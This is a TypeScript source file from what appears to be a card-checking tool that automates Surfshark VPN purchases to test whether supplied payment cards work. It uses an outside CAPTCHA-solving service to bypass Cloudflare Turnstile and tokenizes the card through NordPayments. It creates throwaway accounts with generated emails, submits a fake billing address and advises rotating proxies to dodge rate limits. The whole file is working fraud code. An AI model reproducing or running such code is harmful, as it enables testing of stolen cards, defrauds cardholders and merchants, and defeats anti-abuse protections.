import { proxiedFetch, userAgent } from "@/integrations/checkouters/common";
import type { RawOutcome } from "@/models/checkouter";

function asRecord(value: unknown): Record<string, unknown> {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Record<string, unknown>) : {};
}

export type SurfsharkInput = {
  readonly card: { readonly number: string; readonly cvv: string; readonly month: number; readonly year: number };
  readonly proxyUrl?: string;
  readonly fetch: typeof fetch;
  readonly email?: string;
  readonly name?: string;
};

export async function surfsharkCheckout(input: SurfsharkInput): Promise<RawOutcome> {
  const turnstileResponse = await fetch(
    "https://capsolver-production-60c4.up.railway.app/solve/turnstile?sitekey=0x4AAAAAAAQrk0dm0hmHEuSO&url=https%3A%2F%2Forder.surfshark.com%2F&headless=true",
    {
      headers: { authorization: "solverbyvictus" },
      signal: AbortSignal.timeout(40000),
    },
  ).catch(() => undefined);
  if (!turnstileResponse) {
    return { status: "failed", message: "Failed to solve Turnstile CAPTCHA" };
  }
  const turnstileData = asRecord(await turnstileResponse.json().catch(() => ({})));
  const token = turnstileData.token;
  if (typeof token !== "string" || !token) {
    return { status: "failed", message: "Failed to solve Turnstile CAPTCHA" };
  }

  const holderName = input.name ?? "@WASVICTUS";
  const month = Number(String(input.card.month).length === 2 ? input.card.month : input.card.month);
  const year = String(input.card.year).length === 2 ? Number(`20${input.card.year}`) : Number(input.card.year);
  const tokenizeResponse = await proxiedFetch(input.fetch, input.proxyUrl, "https://iframe-api.nordpayments.com/v1/tokenize", {
    method: "POST",
    headers: {
      "content-type": "application/json",
      origin: "https://iframe-card.nordpayments.com",
      referer: "https://iframe-card.nordpayments.com/",
      "user-agent": userAgent,
    },
    body: JSON.stringify({
      attributes: [],
      public_key: "pub_a9a6f2da7dba5acfe9f6bcc462",
      cardholder_name: holderName,
      primary_account_number: input.card.number,
      expiration_year: year,
      expiration_month: month,
      cvc: input.card.cvv,
    }),
    signal: AbortSignal.timeout(20000),
  });
  const tokenizeData = asRecord(await tokenizeResponse.json().catch(() => ({})));
  if (tokenizeResponse.status >= 300 || !tokenizeData.success) {
    return { status: "failed", message: String(tokenizeData.message ?? "Card tokenization failed (NordPayments)") };
  }
  const paymentToken = String(tokenizeData.token ?? "");
  const fingerprint = String(tokenizeData.fingerprint ?? "");
  const binVal = String(tokenizeData.bin ?? "");
  const lastFour = String(tokenizeData.lastFourDigits ?? "");

  const userEmail = input.email ?? `test.surf${Date.now()}@gmail.com`;
  const userResponse = await proxiedFetch(input.fetch, input.proxyUrl, "https://order.surfshark.com/api/v1/account/users?source=vpn", {
    method: "POST",
    headers: {
      "content-type": "application/json",
      origin: "https://order.surfshark.com",
      referer: "https://order.surfshark.com/?frequency=1&slug=vpn",
      "user-agent": userAgent,
    },
    body: JSON.stringify({ email: userEmail }),
    signal: AbortSignal.timeout(20000),
  });
  const userData = asRecord(await userResponse.json().catch(() => ({})));
  if (userResponse.status >= 400 || !userData.id) {
    return {
      status: userResponse.status === 429 ? "processing" : "failed",
      message:
        userResponse.status === 429
          ? "Rate limited on user creation. Use a proxy or wait."
          : String(userData.message ?? userData.code ?? "Failed to create user account"),
    };
  }
  const customerId = String(userData.id);

  const initiatePayload = {
    packagePlanId: "47cabe48-9dea-4b48-bc76-9d6823ff308b",
    paymentProviderId: "df57a319-cceb-4f4a-8797-1fef8c475b52",
    taxCountry: "US",
    address: { state: "California", zip: "400017" },
    successUrl: "https://order.surfshark.com/process-order/surfshark_nord_payments_card",
    customerId,
    paymentToken,
    card: {
      holderName,
      fingerprint,
      bin: binVal,
      lastFourDigits: lastFour,
      status: "success",
    },
  };
  const initiateResponse = await proxiedFetch(input.fetch, input.proxyUrl, "https://order.surfshark.com/api/v1/payment/intent/initiate", {
    method: "POST",
    headers: {
      accept: "*/*",
      "cf-turnstile-response": token,
      "content-type": "application/json",
      origin: "https://order.surfshark.com",
      referer: "https://order.surfshark.com/?frequency=1&slug=vpn",
      "user-agent": userAgent,
    },
    body: JSON.stringify(initiatePayload),
    signal: AbortSignal.timeout(20000),
  });
  const payloadObj = asRecord(await initiateResponse.json().catch(() => ({})));
  if (initiateResponse.status === 429) {
    return { status: "processing", message: "Rate Limited (HTTP 429) - Cloudflare is blocking the IP. A residential/rotating proxy is recommended." };
  }
  if (
    initiateResponse.status >= 400 ||
    (typeof payloadObj.code === "number" && payloadObj.code >= 400)
  ) {
    return { status: "failed", message: String(payloadObj.message ?? payloadObj.error ?? payloadObj.code ?? "Payment declined or refused.") };
  }
  if (payloadObj.redirectUrl || payloadObj.actionUrl || payloadObj.status === "requires_action" || payloadObj.next_action) {
    return { status: "requires_action", message: "3D Secure or additional authentication required." };
  }
  if (payloadObj.status === "succeeded" || payloadObj.success === true) {
    return { status: "succeeded", message: "Payment completed successfully." };
  }
  return { status: "processing", message: String(payloadObj.message ?? "Payment submitted") };
}